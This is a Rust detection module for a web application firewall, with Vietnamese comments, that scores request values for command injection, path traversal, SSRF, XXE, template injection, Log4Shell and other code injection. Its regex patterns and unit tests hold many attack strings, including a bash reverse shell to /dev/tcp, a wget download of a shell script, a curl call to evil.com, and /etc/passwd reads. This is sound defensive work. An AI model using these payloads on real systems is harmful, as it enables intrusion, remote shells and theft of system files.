//! Command injection, path traversal, SSRF, XXE, SSTI, code/NoSQL/CRLF injection.

use super::{rx, Hit};
use std::net::{IpAddr, Ipv4Addr};

/// Bỏ các ký tự shell coi như rỗng: `c''at`, `c\at`, `c$@at`, `${IFS}`.
fn shell_normalize(v: &str) -> String {
    let s = rx!(r"\$\{IFS[^}]*\}|\$IFS(?:\$\d)?|\{,|<>").replace_all(v, " ");
    let s = rx!(r"\$[@*]|\$\{[@*]\}").replace_all(&s, "");
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let word = |c: Option<&u8>| {
        c.is_some_and(|c| {
            c.is_ascii_alphanumeric() || matches!(c, b'/' | b'?' | b'.' | b'_' | b'-')
        })
    };
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        if matches!(c, b'\'' | b'"') && b.get(i + 1) == Some(&c) {
            i += 2;
            continue;
        }
        if matches!(c, b'\'' | b'"' | b'\\' | b'^')
            && word(out.last())
            && word(b.get(i + 1))
            && c != b'"'
        {
            i += 1;
            continue;
        }
        out.push(c);
        i += 1;
    }
    crate::decode::lossy(out)
}

pub fn command(v: &str) -> Option<Hit> {
    if v.len() < 2
        || !v.bytes().any(|b| {
            matches!(
                b,
                b';' | b'|' | b'&' | b'`' | b'$' | b'\n' | b'/' | b'(' | b'.' | b' ' | b'\\'
            )
        })
    {
        return None;
    }
    let s = shell_normalize(v);
    let mut best: Option<(u8, &'static str)> = None;
    let mut hit = |h: (u8, &'static str)| {
        if best.is_none_or(|b| h.0 > b.0) {
            best = Some(h);
        }
    };
    if rx!(r"\(\s*\)\s*\{\s*[^}]*;\s*\}\s*;").is_match(&s) {
        hit((97, "RCE-SHELLSHOCK"));
    }
    if rx!(r"/dev/(?:tcp|udp)/").is_match(&s) {
        hit((97, "RCE-REVSHELL"));
    }
    if rx!(r"(?i)\b(?:nc|ncat|netcat)(?:\.exe|\.traditional)?\s+(?:-[a-z]*e|.{0,60}-e\s)|\bbash\s+-i\b|\bmkfifo\s+/|\bpowershell(?:\.exe)?\s.{0,80}(?:-e[nc]*\b|-c\w*|iex|downloadstring|invoke-)|\bcmd(?:\.exe)?\s*/c\b|\bcertutil(?:\.exe)?\s+-urlcache").is_match(&s) {
        hit((95, "RCE-REVSHELL"));
    }
    // Dấu ngăn lệnh theo sau là lệnh có tên đặc trưng.
    const STRONG: &str = r"(?:cat|tac|wget|curl|ncat|netcat|nc|bash|dash|zsh|ksh|csh|whoami|uname|ifconfig|ipconfig|netstat|nslookup|ping|traceroute|chmod|chown|python[23]?|perl|ruby|php|lua|powershell|cmd|certutil|tftp|telnet|socat|base64|xxd|systeminfo|tasklist|crontab|useradd|passwd|busybox|nohup|printenv|hostname|awk|gawk|sed|xargs|rm|cp|mv|scp|ssh|kill|ps|ls|sudo|su|touch|mkdir|getent|tar|gcc|openssl)";
    const WEAK: &str = r"(?:id|dir|type|echo|sleep|set|env|sh|find|head|tail|more|less|grep|sort|net|who|w|date|pwd|copy|del|ver|wmic|reg|export|source|exec|eval|cd|test)";
    let strong = rx_dyn(
        &format!(
            r"(?i)(?:[;|&`\n]|\$\(|\|\||&&|<\(|>\()\s*(?:/?(?:[\w.?*-]+/)*)?{STRONG}(?:\.exe)?(?:\s+([^\s=].*)?|[;|&`)<>#]|$)"
        ),
        0,
    );
    if let Some(c) = strong.captures(&s) {
        let m = c.get(0).unwrap().as_str();
        let args = c.get(1).map_or("", |a| a.as_str());
        let first = m.as_bytes()[0];
        let shelly = args.is_empty() || rx!(r"^(?:-|/|\.|\$|\w+\.\w|https?:|[\d.]+|\w*[|;&`>)]|\*|~|'|\w+$)|/etc/|/dev/|/bin/|/tmp/").is_match(args);
        let base = match first {
            b'\n' if !shelly => 40,
            b'\n' => 72,
            b'&' if m.as_bytes().get(1) != Some(&b'&') && args.is_empty() => 72,
            // `A & php developer`: dấu & đơn kèm một từ thường là văn xuôi.
            b'&' if m.as_bytes().get(1) != Some(&b'&') && rx!(r"^\w+$").is_match(args) => 60,
            _ if shelly => 92,
            _ => 66,
        };
        hit((base, "RCE-COMMAND"));
    }
    let weak = rx_dyn(
        &format!(
            r"(?i)(?:;|\|\|?|&&?|`|\$\(|\n)\s*(?:/?(?:[\w.?*-]+/)*)?{WEAK}(?:\.exe)?(?:\s+(?:-\w|/|\.|\$|\d+\s*(?:$|[;|&`)#]))|\s*[;|&`)#]|\s*$)"
        ),
        1,
    );
    if let Some(m) = weak.find(&s) {
        hit((
            if m.as_str().starts_with(['\n', '&']) && !m.as_str().starts_with("&&") {
                55
            } else {
                82
            },
            "RCE-COMMAND",
        ));
    }
    if rx!(r"`[^`\n]{0,40}\b(?:id|whoami|cat|ls|curl|wget|uname|sleep|ping|nslookup)\b[^`\n]{0,200}`|\$\(\s*(?:id|whoami|cat|ls|curl|wget|uname|sleep|ping|nslookup|echo|expr|printf)\b[^)]*\)|\$\(\([^)]*\)\)").is_match(&s) {
        hit((90, "RCE-SUBST"));
    }
    if rx!(r"(?:^|[\s;|&`(=])(?:/usr)?(?:/local)?/s?bin/(?:env\s+)?[\w.?*\[\]-]+").is_match(&s)
        || rx!(r"/(?:b[?*]n|\?in|bi\?|[?*]{2,3})/[\w?*]+").is_match(&s)
    {
        hit((if s.len() < 300 { 80 } else { 55 }, "RCE-PATH"));
    }
    if rx!(r"(?:^|\s)--(?:open-files-in-pager|upload-pack|receive-pack|use-askpass|checkpoint-action|exec)=").is_match(&s) {
        hit((86, "RCE-ARGUMENT"));
    }
    // Toàn bộ giá trị là một câu lệnh.
    if rx!(r"(?i)^\s*(?:sudo\s+)?(?:(?:cat|tac|head|tail|less|more|ls|rm|chmod|touch|nl|strings)\s+(?:-\w+\s+)*(?:/|\.\.?/|~)[\w./*?-]+|(?:wget|curl)\s+(?:-\S+\s+)*(?:https?:|ftp:|[\w.-]+/)\S+|uname\s+-\w+|whoami|ifconfig(?:\s+-a)?|netstat\s+-\w+|net\s+user\b.*|ping\s+-[cn]\s*\d+\s+\S+|(?:python[23]?|perl|ruby|php|node|bash|sh)\s+-[ceri]\s*\S.*)\s*(?:[|;&].*)?$").is_match(&s) {
        hit((84, "RCE-COMMAND"));
    }
    let (mut c, id) = best?;
    if s.len() > 1000 && c < 95 {
        c = c.saturating_sub(25);
    }
    Some(Hit::new(c, id, "Cú pháp thực thi lệnh hệ điều hành"))
}

/// Regex dựng từ `format!`; mỗi `slot` ứng với một mẫu cố định.
fn rx_dyn(p: &str, slot: usize) -> &'static regex::Regex {
    use std::sync::OnceLock;
    static R: [OnceLock<regex::Regex>; 2] = [OnceLock::new(), OnceLock::new()];
    R[slot].get_or_init(|| super::compile(p))
}

pub fn traversal(v: &str) -> Option<Hit> {
    let mut best = 0u8;
    let mut id = "LFI-TRAVERSAL";
    let mut hit = |s: u8, i: &'static str| {
        if s > best {
            best = s;
            id = i;
        }
    };
    let s = v.replace('\\', "/");
    let s = rx!(r"/(?:\./)+").replace_all(&s, "/");
    let sens = rx!(r"(?i)(?:^|[/\s:=])(?:etc/(?:passwd|shadow|group|hosts|issue|hostname|crontab|ssh/|mysql/|nginx/|apache2?/|httpd/|sudoers|resolv\.conf)|proc/(?:self|version|cmdline|net|\d+)/?|win(?:dows|nt)/(?:win\.ini|system32|system\.ini|repair)|boot\.ini|inetpub/|var/log/|root/\.(?:ssh|bash|aws)|\.ssh/(?:id_|authorized)|web-inf/|meta-inf/|usr/local/(?:apache|nginx|tomcat|etc)/|php\.ini|wp-config\.php)").is_match(&s);
    let ups = rx!(r"(?:^|[/=:])\.{2,}/+|\.\.;/|/\.\.$|\.{4,}//")
        .find_iter(&s)
        .count()
        + rx!(r"\.\./\.\./").find_iter(&s).count();
    if ups >= 1 && sens {
        hit(96, "LFI-TRAVERSAL");
    } else if s.contains("..;/") {
        hit(86, "LFI-TRAVERSAL");
    } else if ups >= 1 {
        let css = rx!(r"(?i)url\(\s*.?\.\./|(?:src|href)\s*=\s*.?\.\./").is_match(&s);
        let clean_start = s.starts_with("../") || s.starts_with("/..") || s.starts_with("./..");
        hit(
            if css || s.len() > 500 {
                40
            } else if ups >= 3 {
                88
            } else if ups == 2 {
                74
            } else if clean_start {
                60
            } else {
                50
            },
            "LFI-TRAVERSAL",
        );
    }
    if sens && s.len() < 200 {
        let abs = rx!(r"(?i)^(?:file:/*|[a-z]:)?/*(?:etc|proc|windows|winnt|boot\.ini|root|var/log|inetpub|web-inf|usr/local)").is_match(s.trim());
        hit(if abs { 88 } else { 58 }, "LFI-SENSITIVE");
    }
    if rx!(r"(?i)(?:^|[=\s'(/])(?:php://(?:filter|input|fd|output|memory|temp)|expect://|phar://|zip://|compress\.(?:zlib|bzip2)://|glob://|ogg://|ssh2\.\w+://|data://text|data:text/plain;base64,|jar:(?:http|file))").is_match(&s) {
        hit(if s.len() < 400 { 93 } else { 72 }, "LFI-WRAPPER");
    }
    if rx!(r"(?i)^\s*(?:file|netdoc|local_file):/{1,3}").is_match(&s) {
        hit(84, "LFI-WRAPPER");
    }
    if rx!(r"\x00(?:$|\.\w{2,5}$)").is_match(v)
        && v.len() < 300
        && !v
            .chars()
            .any(|c| c == '\u{FFFD}' || (c.is_control() && c != '\0'))
    {
        hit(80, "LFI-NULLBYTE");
    }
    (best > 0).then(|| Hit::new(best, id, "Truy cập tệp ngoài thư mục cho phép"))
}

/// Hiểu các cách viết IPv4 lạ: thập phân, thập lục, bát phân, rút gọn.
fn loose_ipv4(h: &str) -> Option<Ipv4Addr> {
    let parts: Vec<&str> = h.trim_end_matches('.').split('.').collect();
    if parts.is_empty() || parts.len() > 4 {
        return None;
    }
    let nums: Vec<u64> = parts
        .iter()
        .map(|p| {
            if let Some(x) = p.strip_prefix("0x").or_else(|| p.strip_prefix("0X")) {
                u64::from_str_radix(x, 16).ok()
            } else if p.len() > 1 && p.starts_with('0') {
                u64::from_str_radix(p, 8).ok()
            } else {
                p.parse().ok()
            }
        })
        .collect::<Option<_>>()?;
    let (last, head) = nums.split_last()?;
    if head.iter().any(|&n| n > 255) || *last >= 1u64 << (8 * (4 - head.len())) {
        return None;
    }
    let mut v = 0u64;
    for (i, n) in head.iter().enumerate() {
        v |= n << (24 - 8 * i);
    }
    Some(Ipv4Addr::from((v | last) as u32))
}

pub fn ssrf(v: &str) -> Option<Hit> {
    let t = v.trim();
    if t.starts_with("unix:") && (t.contains('|') || t.len() > 500) {
        return Some(Hit::new(
            90,
            "SSRF-UNIX",
            "Chuyển hướng proxy qua unix socket",
        ));
    }
    if t.len() > 2048 {
        return None;
    }
    if rx!(r"(?i)^(?:url:)?(?:gopher|dict|ldaps?|tftp|sftp|rmi|jar|netdoc)://").is_match(t) {
        return Some(Hit::new(90, "SSRF-SCHEME", "Giao thức nội bộ trong URL"));
    }
    let c = rx!(r"(?i)^(?:url:)?(?:https?:|ftp:)?[/\\]{2}([^/\\?#]*)").captures(t)?;
    let auth = c.get(1)?.as_str();
    let host = auth.rsplit('@').next()?.to_ascii_lowercase();
    let host = if host.starts_with('[') {
        host.trim_start_matches('[').split(']').next()?.to_owned()
    } else {
        host.split(':').next()?.to_owned()
    };
    let host = host.replace('。', ".");
    if matches!(
        host.as_str(),
        "metadata.google.internal" | "metadata" | "instance-data" | "metadata.tencentyun.com"
    ) {
        return Some(Hit::new(
            95,
            "SSRF-METADATA",
            "Truy cập metadata của máy chủ đám mây",
        ));
    }
    if host == "localhost" || host.ends_with(".localhost") || host == "localhost.localdomain" {
        return Some(Hit::new(74, "SSRF-LOOPBACK", "URL trỏ về máy cục bộ"));
    }
    if rx!(r"(?:^|\.)(?:nip\.io|sslip\.io|xip\.io|localtest\.me|lvh\.me|vcap\.me)$").is_match(&host)
    {
        return Some(Hit::new(78, "SSRF-REBIND", "Tên miền trỏ về IP nội bộ"));
    }
    let ip: IpAddr = host
        .parse()
        .ok()
        .or_else(|| loose_ipv4(&host).map(IpAddr::V4))?;
    let ip = waf_types::net::canonical(ip);
    let odd = host.parse::<IpAddr>().is_err();
    if ip == IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254))
        || ip == IpAddr::V4(Ipv4Addr::new(100, 100, 100, 200))
        || host.starts_with("fd00:ec2")
    {
        return Some(Hit::new(
            97,
            "SSRF-METADATA",
            "Truy cập metadata của máy chủ đám mây",
        ));
    }
    if !waf_types::net::is_public_ip(ip) {
        return Some(Hit::new(
            if odd || ip.is_loopback() || ip.is_unspecified() {
                88
            } else {
                66
            },
            "SSRF-PRIVATE",
            "URL trỏ về mạng nội bộ",
        ));
    }
    odd.then(|| Hit::new(72, "SSRF-OBFUSCATED", "Địa chỉ IP bị che giấu trong URL"))
}

pub fn xxe(v: &str) -> Option<Hit> {
    if !v.contains('<') {
        return None;
    }
    let (s, id) = if rx!(r"(?is)<!ENTITY\s+[^>]*?(?:SYSTEM|PUBLIC)\s*[\x22']").is_match(v) {
        (97, "XXE-EXTERNAL")
    } else if rx!(r"(?is)<!ENTITY\s+%?\s*\w+").is_match(v) {
        (88, "XXE-ENTITY")
    } else if rx!(r"(?is)<!DOCTYPE\s+[\w:]+\s+SYSTEM\s*[\x22']").is_match(v) {
        (84, "XXE-DOCTYPE")
    } else if rx!(
        r"(?i)<(?:\w+:)?include\s[^>]*(?:href|parse)\s*=|http://www\.w3\.org/2001/XInclude"
    )
    .is_match(v)
    {
        (86, "XXE-XINCLUDE")
    } else {
        return None;
    };
    Some(Hit::new(s, id, "Thực thể XML ngoài"))
}

/// Nội dung nằm giữa các cặp dấu biểu thức, kèm cờ cho biết có phải `<% %>` không.
/// Mỗi cặp dấu được quét tuyến tính; regex tương đương có thể bị chuỗi `{{{{` làm chậm bậc hai.
fn expressions(v: &str) -> Vec<(&str, bool)> {
    const MAX: usize = 1600;
    let mut out = Vec::new();
    for (open, close) in [
        ("{{", "}}"),
        ("${", "}"),
        ("#{", "}"),
        ("*{", "}"),
        ("@{", "}"),
        ("<%", "%>"),
        ("{%", "%}"),
    ] {
        let (mut pos, mut end) = (0, 0);
        while let Some(p) = v[pos..].find(open) {
            let start = pos + p + open.len();
            if end < start {
                match v[start..].find(close) {
                    Some(e) => end = start + e,
                    None => break,
                }
            }
            if end - start <= MAX {
                if end > start {
                    let e = &v[start..end];
                    out.push((e.strip_prefix('=').unwrap_or(e), open == "<%"));
                }
                pos = end + close.len();
            } else {
                pos = start;
            }
        }
    }
    out
}

pub fn ssti(v: &str) -> Option<Hit> {
    if !v.contains(['{', '%', '#', '@']) {
        return None;
    }
    // `$\\A{...}`: né bộ lọc EL bằng ký tự thoát.
    if rx!(r"\$\\+[A-Za-z]?\{[^}]+\}").is_match(v) {
        return Some(Hit::new(
            90,
            "SSTI-ESCAPED",
            "Biểu thức template phía máy chủ",
        ));
    }
    let mut best = 0;
    for (e, erb) in expressions(v) {
        if rx!(r"(?i)__(?:class|globals|mro|subclasses|base|bases|init|builtins|import)__|\bconstructor\b|\b_self\b|\.env\b|\blipsum\b|\bcycler\b|\bjoiner\b|\bself\.|\bconfig\.items|\brequest\.(?:application|__|attr|environ)|getRuntime|ProcessBuilder|\bT\s*\(\s*[a-z]+\.[\w.]+|freemarker|\bnew\s+java|\bjava\.|\bgetClass\b|\|\s*attr\s*\(|registerUndefinedFilterCallback|\|\s*(?:filter|map|sort|reduce)\s*\(\s*['\x22]?(?:system|exec|passthru)|\bpopen\b|\bsystem\s*\(|\bexec\s*\(|\bReflection|\bscope\b.{0,40}\bvar").is_match(e) {
            best = best.max(94);
        } else if rx!(r"^\s*['\x22]?\d+['\x22]?\s*[*+]\s*['\x22]?\d+['\x22]?\s*$").is_match(e) {
            best = best.max(86);
        } else if erb {
            best = best.max(62);
        }
    }
    if rx!(r"(?i)<#assign\s|\$class\.inspect|#set\s*\(\s*\$\w+\s*=|\{php\}|\{\$smarty|\{(?:system|exec|passthru|phpinfo|if\s+\w+\s*\()\b[^}]*\(").is_match(v) {
        best = best.max(86);
    }
    (best > 0).then(|| Hit::new(best, "SSTI-EXPR", "Biểu thức template phía máy chủ"))
}

/// Rút gọn lookup lồng nhau của Log4j: `${lower:j}`, `${::-n}`, `${env:X:-d}`.
fn collapse_lookups(v: &str) -> String {
    let mut s = v.to_owned();
    for _ in 0..12 {
        let n = rx!(r"(?i)\$\{(?:lower|upper):([^${}]*)\}")
            .replace_all(&s, "$1")
            .into_owned();
        let n = rx!(r"\$\{[^${}]*:-([^${}]*)\}")
            .replace_all(&n, "$1")
            .into_owned();
        if n == s {
            break;
        }
        s = n;
    }
    s
}

pub fn code(v: &str) -> Option<Hit> {
    let mut best = 0u8;
    let mut id = "CODE-PHP";
    let mut hit = |s: u8, i: &'static str| {
        if s > best {
            best = s;
            id = i;
        }
    };
    if v.contains("${") {
        let c = collapse_lookups(v);
        if rx!(r"(?i)\$\{\s*jndi\s*:|jndi:(?:ldaps?|rmi|dns|iiop|corba|nis|nds|https?)").is_match(&c) {
            hit(99, "CODE-LOG4SHELL");
        } else if rx!(r"(?i)\$\{(?:sys|env|java|ctx|main|date|docker|k8s|spring|lower|upper|bundle|script|dns|url|base64decoder):").is_match(v) {
            hit(86, "CODE-LOOKUP");
        }
    }
    let long = v.len() > 2000;
    if rx!(r"(?i)<\?(?:php\b|=)|<\?\s+\$").is_match(v) {
        hit(if long { 75 } else { 92 }, "CODE-PHP");
    }
    if rx!(r"\$_(?:GET|POST|REQUEST|COOKIE|SERVER|FILES|SESSION|ENV)\s*\[|\$GLOBALS\b|\$\{?_(?:GET|POST)|@?\$\w+\s*\(\s*\$").is_match(v) {
        hit(if long { 68 } else { 86 }, "CODE-PHP");
    }
    if rx!(r"(?i)\b(?:phpinfo\s*\(\s*\)|(?:eval|assert|system|shell_exec|passthru|popen|proc_open|pcntl_exec|create_function|call_user_func(?:_array)?|base64_decode|gzinflate|str_rot13|file_put_contents|file_get_contents|highlight_file|show_source|ini_set|include(?:_once)?|require(?:_once)?|print_r|var_dump|die|md5|chr|fopen|fwrite|unlink|readfile|move_uploaded_file)\s*\(\s*(?:['\x22$@]|base64|\d|pos|current|getallheaders|hex2bin|chr))").is_match(v) {
        let strong = rx!(r"(?i)phpinfo|eval|assert|system|exec|passthru|popen|proc_open|create_function|call_user_func|gz|rot13|put_contents|highlight|show_source").is_match(v);
        hit(match (strong, v.len()) { (true, 0..=600) => 86, (true, _) => 60, (false, 0..=200) => 72, _ => 40 }, "CODE-PHP");
    }
    if rx!(r#"(?:^|[^\w])(?:O:\+?\d+:"[^"]{1,200}":\d+:\{|C:\d+:"[^"]{1,200}":\d+:\{)"#).is_match(v)
    {
        hit(92, "CODE-DESERIALIZE");
    }
    if v.starts_with("rO0AB")
        || v.contains("\u{FFFD}\u{FFFD}\0\u{5}sr")
        || v.contains("aced0005737200")
        || v.starts_with("AAEAAAD/////")
        || v.starts_with("H4sIAAAAAAAAAJ")
    {
        hit(94, "CODE-DESERIALIZE");
    }
    if rx!(r"(?i)java\.lang\.(?:Runtime|ProcessBuilder|Class|System|Thread|reflect)|getRuntime\s*\(\s*\)|\bProcessBuilder\s*\(|_memberAccess|#context\b|#_memberAccess|@java\.|@ognl\.|\bognl\.|\bxwork\b|JndiLoginModule|OgnlContext|\bClass\.forName\s*\(|javax\.script|ScriptEngineManager|com\.sun\.(?:rowset|org\.apache)|org\.apache\.commons\.collections|springframework\.(?:context|expression)|defineClass\s*\(").is_match(v) {
        hit(if long { 76 } else { 93 }, "CODE-JAVA");
    }
    if rx!(r"(?i)class\s*[.\[]\s*(?:module|classLoader|protectionDomain)").is_match(v) {
        hit(95, "CODE-SPRING");
    }
    if rx!(r"(?i)require\s*\(\s*['\x22`](?:node:)?(?:child_process|fs|vm|net|os)['\x22`]|process\s*\.\s*(?:mainModule|binding|env\b|exit\s*\()|child_process|_\$\$ND_FUNC\$\$_|global\.process").is_match(v) {
        hit(if long { 70 } else { 90 }, "CODE-NODE");
    }
    if rx!(r"__import__\s*\(|\bos\s*\.\s*(?:system|popen|exec\w*)\s*\(|\bsubprocess\s*\.\s*(?:Popen|call|run|check_output)|\b(?:eval|exec)\s*\(\s*(?:compile|__|open|input)|c(?:os|posix)\n(?:system|popen)\n|__(?:globals|subclasses|builtins)__").is_match(v) {
        hit(if long { 70 } else { 91 }, "CODE-PYTHON");
    }
    if rx!(r"__proto__|\bconstructor\s*[.\[]\s*['\x22]?prototype").is_match(v) {
        hit(88, "CODE-PROTOTYPE");
    }
    if rx!(r"(?i)\\think\\|invokefunction|\brunphp\s*=").is_match(v) {
        hit(90, "CODE-FRAMEWORK");
    }
    if rx!(r"(?i)<!--\s*#\s*(?:exec|include|echo|config|printenv)\b").is_match(v) {
        hit(90, "CODE-SSI");
    }
    if rx!(r"\*\)\s*\(+\s*[|&]?\s*\(?\w+\s*=|\)\s*\(\s*[|&!]\s*\(|\*\)\(\w+=").is_match(v) {
        hit(82, "CODE-LDAP");
    }
    if rx!(r"(?i)'\s*or\s+(?:count|name|position|contains|string-length|substring)\s*\(|\b(?:ancestor|child|descendant|following|parent|self)::(?:\*|\w)").is_match(v) {
        hit(80, "CODE-XPATH");
    }
    if rx!(r"(?i)<%@?\s*(?:page|import|eval|execute|response|request)|\b(?:Response\.Write|Server\.CreateObject|WScript\.Shell|Execute(?:Global)?\s*\(\s*Request|Runtime\.exec|CreateObject\s*\()").is_match(v) {
        hit(if long { 72 } else { 88 }, "CODE-ASP");
    }
    (best > 0).then(|| Hit::new(best, id, "Mã phía máy chủ trong tham số"))
}

pub fn nosql(name: &str, v: &str) -> Option<Hit> {
    if rx!(r"\$(?:where|function|accumulator)\b").is_match(name) {
        return Some(Hit::new(90, "NOSQL-WHERE", "Toán tử NoSQL thực thi mã"));
    }
    if rx!(r"\[\$(?:ne|eq|gte?|lte?|n?in|regex|exists|not|or|and|nor|type|expr|size|all|mod)\]")
        .is_match(name)
    {
        return Some(Hit::new(
            90,
            "NOSQL-OPERATOR",
            "Toán tử NoSQL trong tên tham số",
        ));
    }
    if rx!(r"(?:^|\.)\$(?:ne|gte?|lte?|n?in|regex|exists|nor|expr)$").is_match(name) {
        return Some(Hit::new(72, "NOSQL-OPERATOR", "Toán tử NoSQL trong JSON"));
    }
    if rx!(r"(?i)['\x22]\s*(?:\|\||&&)\s*(?:this\.|['\x22\d]\w*['\x22]?\s*={2,3})|;\s*return\s+(?:true|this|\d)|\bthis\.\w+\s*(?:={2,3}|\.match\s*\()|\{\s*['\x22]?\$(?:ne|gt|where|regex)['\x22]?\s*:|db\.\w+\.(?:find|drop|insert|remove|update)\w*\s*\(").is_match(v) && v.len() < 500 {
        return Some(Hit::new(82, "NOSQL-EXPR", "Biểu thức NoSQL"));
    }
    None
}

pub fn crlf(v: &str) -> Option<Hit> {
    if !v.contains(['\r', '\n']) {
        return None;
    }
    if rx!(r"(?i)[\r\n]\s*(?:set-cookie|location|content-(?:type|length|disposition|encoding)|transfer-encoding|refresh|access-control-[\w-]+|x-[\w-]+|host|link)\s*:").is_match(v) || rx!(r"(?i)[\r\n]\s*(?:HTTP/\d|(?:GET|POST|PUT|HEAD|DELETE)\s+\S+\s+HTTP/)").is_match(v) {
        return Some(Hit::new(90, "CRLF-HEADER", "Chèn header HTTP"));
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn c(h: Option<Hit>) -> u8 {
        h.map_or(0, |h| h.confidence)
    }

    #[test]
    fn command_injection() {
        for a in [
            "127.0.0.1;cat /etc/passwd",
            "a|whoami",
            "$(id)",
            "`id`",
            "x && wget http://e.com/a.sh",
            "() { :;}; /bin/bash -c id",
            "bash -i >& /dev/tcp/1.2.3.4/80 0>&1",
            ";c''at${IFS}/etc/passwd",
            "1;c\\at /etc/passwd",
            "|ping -c 1 1.1.1.1",
            ";id",
            "1\nwhoami",
            "/bin/cat /etc/passwd",
            "& ping -n 3 127.0.0.1 &",
            "$(curl evil.com)",
        ] {
            assert!(c(command(a)) >= 70, "{a:?} => {:?}", command(a));
        }
        for b in [
            "a & b",
            "http://x.vn/?a=1&id=5&sort=asc",
            "cats; dogs",
            "Black | White",
            "R&D",
            "price: $5 (sale)",
            "Tôi; bạn & php developer",
            "find me; more info",
            "salt & pepper",
            "node/12/edit",
            "first line\nsecond line",
            "Line\nls is a command",
            "A&W",
        ] {
            assert!(c(command(b)) < 70, "{b:?} => {:?}", command(b));
        }
    }

    #[test]
    fn traversal_and_files() {
        for a in [
            "../../../../etc/passwd",
            "..\\..\\windows\\win.ini",
            "/etc/passwd",
            "php://filter/convert.base64-encode/resource=index.php",
            "....//....//etc/passwd",
            "file:///etc/hosts",
            "c:\\windows\\win.ini",
            "a.php\0.jpg",
        ] {
            assert!(c(traversal(a)) >= 70, "{a:?}");
        }
        for b in [
            "../images/a.png",
            "a...b",
            "2024/01/02",
            "https://a.vn/etc",
            "chờ... / xong",
            "v1..v2",
        ] {
            assert!(c(traversal(b)) < 70, "{b:?} => {:?}", traversal(b));
        }
    }

    #[test]
    fn ssrf_urls() {
        for a in [
            "http://169.254.169.254/latest/meta-data/",
            "http://2130706433/",
            "http://0x7f.1/",
            "gopher://127.0.0.1:6379/_",
            "http://[::1]/",
            "http://a@127.0.0.1/",
            "//localhost/x",
            "http://127.0.0.1.nip.io",
        ] {
            assert!(c(ssrf(a)) >= 70, "{a}");
        }
        for b in [
            "https://hitechcloud.vn/a",
            "http://1.1.1.1/",
            "10.0.0.1",
            "12345",
        ] {
            assert!(c(ssrf(b)) < 70, "{b}");
        }
    }

    #[test]
    fn templates_and_code() {
        for a in [
            "{{7*7}}",
            "${7*7}",
            "{{''.__class__.__mro__[1]}}",
            "<%= 7*7 %>",
            "#{7*7}",
            "${a} ${b} ${c} {{x}} <%= 7*7 %>",
            "${T(java.lang.Runtime).getRuntime()}",
        ] {
            assert!(c(ssti(a)) >= 70, "{a}");
        }
        for a in [
            "${jndi:ldap://e/a}",
            "${${lower:j}ndi:${lower:l}dap://e/a}",
            "${${::-j}${::-n}di:rmi://x}",
            "<?php system($_GET[1]);",
            "O:8:\"stdClass\":1:{s:1:\"a\";}",
            "class.module.classLoader.resources",
            "__proto__",
            "eval($_POST['a'])",
            "require('child_process')",
            "rO0ABXNyABF",
        ] {
            assert!(c(code(a)) >= 70, "{a}");
        }
        for b in ["{{ user.name }}", "Hi ${name}", "100% {ok}", "{% trans %}"] {
            assert!(c(ssti(b)) < 70 && c(code(b)) < 70, "{b}");
        }
        assert!(c(nosql("user[$ne]", "")) >= 70);
        assert!(c(crlf("a\r\nSet-Cookie: x=1")) >= 70);
        assert!(c(crlf("dòng 1\r\ndòng 2: ok")) < 70);
        assert!(
            c(xxe(
                "<!DOCTYPE a [<!ENTITY x SYSTEM \"file:///etc/passwd\">]>"
            )) >= 70
        );
    }
}
